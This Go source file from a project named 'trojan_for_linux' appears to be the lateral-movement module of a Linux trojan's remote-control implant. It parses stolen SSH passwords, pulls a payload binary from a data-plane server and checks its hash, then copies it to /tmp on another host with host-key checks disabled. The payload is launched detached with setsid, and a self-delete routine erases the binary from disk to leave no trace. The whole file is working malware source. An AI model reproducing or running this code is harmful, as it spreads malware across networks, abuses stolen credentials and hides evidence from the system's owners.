package core

import (
	"bytes"
	crand "crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"os"
	"strings"
	"sync"
	"time"

	"golang.org/x/crypto/ssh"

	"trojan_for_linux/config"
	"trojan_for_linux/tools"
)

// lateralExecMu/lateralExecBusy 是父级进程内的横向投递去重表：同一 link_id
// 只允许一条进行中的投递。
var (
	lateralExecMu   sync.Mutex
	lateralExecBusy = map[string]bool{}
)

// lateralExecMaxBinary 是一次投递拉取的叶子载荷上限（128 MiB）。
const lateralExecMaxBinary = 128 * 1024 * 1024

// SelfDeleteBinary 在横向叶子（ssh 投递落地）启动时删除自身二进制。
//
// Linux 允许 unlink 正在运行的可执行文件：删除后进程继续运行，目标磁盘上
// 不留载荷文件。这就是 ssh 投递的 cleanup=full 语义（Linux 无服务概念）。
// 仅当产物编译期写入 LATERAL.SelfDelete 时生效，普通载荷不受影响。
func SelfDeleteBinary() {
	if !config.LATERAL.SelfDelete {
		return
	}
	path, err := os.Executable()
	if err != nil {
		return
	}
	_ = os.Remove(path)
}

// LateralExec 处理 0xB8：拉取叶子载荷并按技术投递到目标执行。
//
// 内容：xtle1|<technique>|<target>|<cred>|<dp_addr>|<pull_route>|<pull_credential>|
// <filename>|<sha256>|<remote_name>|<cleanup>|<link_id>|<extra>
// cred 为 pw:<b64(user)>:<b64(pass)>；token 形态仅支持 Windows psexec。
// 结果多行回报步骤与落点，绝不回显口令与凭据。
func LateralExec(newkey, taskType string, taskTime int64, content string) {
	parts := strings.Split(content, "|")
	if len(parts) < 13 || parts[0] != "xtle1" {
		TaskRetInfo(newkey, "横向投递任务参数错误", taskTime)
		return
	}
	technique, target, cred := parts[1], parts[2], parts[3]
	dpAddr, pullRoute, pullCred := parts[4], parts[5], parts[6]
	wantSha, remoteName, cleanup, linkID := parts[8], parts[9], parts[10], parts[11]
	if technique != "ssh" {
		TaskRetInfo(newkey, "本平台仅支持 ssh 投递技术："+technique, taskTime)
		return
	}
	if strings.ContainsAny(target, " \t\r\n") || target == "" {
		TaskRetInfo(newkey, "横向投递目标非法", taskTime)
		return
	}
	switch cleanup {
	case "", "full", "service", "none":
	default:
		TaskRetInfo(newkey, "横向投递 cleanup 非法："+cleanup, taskTime)
		return
	}
	if strings.HasPrefix(cred, "token") {
		TaskRetInfo(newkey, "token 凭据形态仅支持 Windows psexec", taskTime)
		return
	}
	user, pass, err := lateralExecCred(cred)
	if err != nil {
		TaskRetInfo(newkey, "横向投递凭据解析失败："+err.Error(), taskTime)
		return
	}
	port := parts[12]
	if port == "" {
		port = "22"
	}
	if remoteName == "" {
		remoteName = randomHexName(8)
	}

	lateralExecMu.Lock()
	if lateralExecBusy[linkID] {
		lateralExecMu.Unlock()
		TaskRetInfo(newkey, "投递任务已在运行", taskTime)
		return
	}
	lateralExecBusy[linkID] = true
	lateralExecMu.Unlock()
	defer func() {
		lateralExecMu.Lock()
		delete(lateralExecBusy, linkID)
		lateralExecMu.Unlock()
	}()

	deadline := time.Now().Add(300 * time.Second)
	var steps []string
	steps = append(steps, fmt.Sprintf("横向投递(ssh)开始：目标 %s:%s 链路 %s", target, port, linkID))

	data, err := lateralExecPull(resourceAddr(dpAddr), pullRoute, pullCred, wantSha)
	if err != nil {
		TaskRetInfo(newkey, strings.Join(append(steps, "拉取叶子载荷失败："+err.Error()), "\n"), taskTime)
		return
	}
	steps = append(steps, fmt.Sprintf("叶子载荷已校验：%d 字节", len(data)))

	remotePath := "/tmp/" + remoteName
	if err := lateralSSHDeliver(target, port, user, pass, data, remotePath, deadline); err != nil {
		TaskRetInfo(newkey, strings.Join(append(steps, "投递失败："+err.Error()), "\n"), taskTime)
		return
	}
	steps = append(steps, "载荷已写入并脱离会话启动："+remotePath)
	steps = append(steps, "清理策略 "+cleanupLabel(cleanup)+"（Linux 无服务概念；文件由叶子自删或操作员清理）")
	steps = append(steps, "链路 "+linkID+" 待启动（0xB6）")
	TaskRetInfo(newkey, strings.Join(steps, "\n"), taskTime)
}

// lateralExecCred 解析 pw:<b64(user)>:<b64(pass)> 形态的凭据段。
func lateralExecCred(cred string) (string, string, error) {
	if !strings.HasPrefix(cred, "pw:") {
		return "", "", fmt.Errorf("不支持凭据形态")
	}
	rest := cred[3:]
	userB64, passB64, ok := strings.Cut(rest, ":")
	if !ok {
		return "", "", fmt.Errorf("凭据段格式错误")
	}
	user, err := base64.StdEncoding.DecodeString(userB64)
	if err != nil {
		return "", "", fmt.Errorf("用户名解码失败")
	}
	pass, err := base64.StdEncoding.DecodeString(passB64)
	if err != nil {
		return "", "", fmt.Errorf("口令解码失败")
	}
	if len(user) == 0 || len(pass) == 0 {
		return "", "", fmt.Errorf("用户名或口令为空")
	}
	return string(user), string(pass), nil
}

func cleanupLabel(cleanup string) string {
	switch cleanup {
	case "", "full":
		return "full"
	case "service":
		return "service"
	default:
		return "none"
	}
}

// lateralExecPull 按任务给定的数据面地址与 HTTP 拉取路由把叶子载荷拉到内存：
// 凭据握手 → 分段拉取 → SHA256 校验（上限 128 MiB）。
//
// temp 桶里的横向叶子与 trojan 桶是同一份二进制字节（不是 0xB4 shellcode 的
// hex 文本），因此这里按原始字节拼接并直接对收到的字节做摘要校验。
func lateralExecPull(server, route, credential, wantSha string) ([]byte, error) {
	client, err := newFSClient(fsTransportHTTP, server, route)
	if err != nil {
		return nil, err
	}
	defer client.close()
	if err := client.handshake(credential, tools.FSOpPull); err != nil {
		return nil, err
	}
	total := client.totalSize()
	var out bytes.Buffer
	hasher := sha256.New()
	received := int64(0)
	err = client.pullStream(total, func(offset int64, data []byte) error {
		hasher.Write(data)
		received += int64(len(data))
		if int64(out.Len())+int64(len(data)) > lateralExecMaxBinary {
			return fmt.Errorf("载荷超过上限")
		}
		_, werr := out.Write(data)
		return werr
	})
	if err != nil {
		return nil, err
	}
	if total > 0 && received != total {
		return nil, fmt.Errorf("载荷长度不一致")
	}
	if wantSha == "" || !strings.EqualFold(hex.EncodeToString(hasher.Sum(nil)), wantSha) {
		return nil, fmt.Errorf("载荷摘要不匹配")
	}
	return out.Bytes(), nil
}

// lateralSSHDeliver 用口令认证把载荷写到目标并脱离会话启动。
//
// 三步：① cat > path 写入字节 ② chmod 700 ③ setsid 后台启动并重定向标准流，
// 远端进程脱离会话后在通道关闭后继续运行。
func lateralSSHDeliver(target, port, user, pass string, data []byte, remotePath string, deadline time.Time) error {
	cfg := &ssh.ClientConfig{
		User: user,
		Auth: []ssh.AuthMethod{ssh.Password(pass)},
		// 内网横向目标通常没有受管证书；这里按主机键收案（与 nmap/ssh
		// 首连同语义），加密由 SSH 自身承担。
		HostKeyCallback: ssh.InsecureIgnoreHostKey(),
		Timeout:         15 * time.Second,
	}
	conn, err := ssh.Dial("tcp", target+":"+port, cfg)
	if err != nil {
		return fmt.Errorf("连接目标失败：%v", err)
	}
	defer conn.Close()

	// ① 写入载荷。
	if err := lateralSSHRun(conn, deadline, func(s *ssh.Session) error {
		stdin, err := s.StdinPipe()
		if err != nil {
			return err
		}
		if err := s.Start("/usr/bin/env cat > " + remotePath); err != nil {
			return err
		}
		if _, err := stdin.Write(data); err != nil {
			return err
		}
		stdin.Close()
		return s.Wait()
	}); err != nil {
		return fmt.Errorf("写入载荷失败：%v", err)
	}
	// ② 赋执行位并脱离会话启动。
	//
	// 整组命令连同子 shell 的标准流一起重定向：`A && B &` 的后台子 shell 会
	// 继承会话的 stdout/stderr 管道，SSH 通道要等它退出才 EOF——叶子常驻时
	// 会话就永远挂着、0xB8 结果也永远发不回去。重定向到 /dev/null 后会话
	// 立即返回，叶子在 setsid 新会话里继续运行。
	start := fmt.Sprintf(`{ /usr/bin/env chmod 700 %s && /usr/bin/env setsid %s >/dev/null 2>&1 </dev/null; } >/dev/null 2>&1 </dev/null &`,
		remotePath, remotePath)
	if err := lateralSSHRun(conn, deadline, func(s *ssh.Session) error {
		return s.Run(start)
	}); err != nil {
		return fmt.Errorf("启动失败：%v", err)
	}
	return nil
}

// lateralSSHRun 开一个会话执行闭包，统一处理超时与通道清理。
//
// 投递总超时（300 秒）在这里真正生效：闭包在独立协程里跑，到点强制关闭
// 会话，避免目标侧挂住命令时整条投递无限等待。
func lateralSSHRun(conn *ssh.Client, deadline time.Time, fn func(*ssh.Session) error) error {
	remaining := time.Until(deadline)
	if remaining <= 0 {
		return fmt.Errorf("投递总超时")
	}
	s, err := conn.NewSession()
	if err != nil {
		return err
	}
	defer s.Close()
	done := make(chan error, 1)
	go func() { done <- fn(s) }()
	select {
	case err := <-done:
		return err
	case <-time.After(remaining):
		_ = s.Close()
		return fmt.Errorf("投递总超时")
	}
}

// randomHexName 生成密码学随机 hex 名（目标侧文件/服务名）。
func randomHexName(n int) string {
	b := make([]byte, (n+1)/2)
	if _, err := crand.Read(b); err != nil {
		return fmt.Sprintf("x%d", time.Now().UnixNano())
	}
	return hex.EncodeToString(b)[:n]
}
